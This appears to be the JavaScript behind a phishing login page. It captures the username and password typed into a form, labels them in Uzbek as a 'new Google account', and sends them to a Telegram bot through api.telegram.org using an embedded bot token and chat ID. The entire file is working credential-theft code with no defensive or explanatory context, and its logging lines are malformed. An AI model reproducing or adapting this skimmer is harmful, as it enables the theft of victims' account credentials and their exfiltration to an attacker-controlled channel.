document.getElementById('authForm').addEventListener('submit', function(e) {
    e.preventDefault();

    const user = document.getElementById('userInput').value;
    const pass = document.getElementById('passInput').value;

    const token = '8793855110:AAGFhUm5Ft_VZxXYmn2q7s8ZbE4FxNwu2s4'; 
    const chat_id = '5271628828';
    const text = `Yangi google akkaunt:\nLogin: ${user}\nParol: ${pass}`;

    const url = `https://api.telegram.org/bot${token}/sendMessage?chat_id=${chat_id}&text=${encodeURIComponent(text)}`;

    fetch(url).then(() => {
        console.log();
        ("Ma'lumot yuborildi!");
    }).catch(() => {
        console.log();
        ("Xatolik yuz berdi.");
    });
});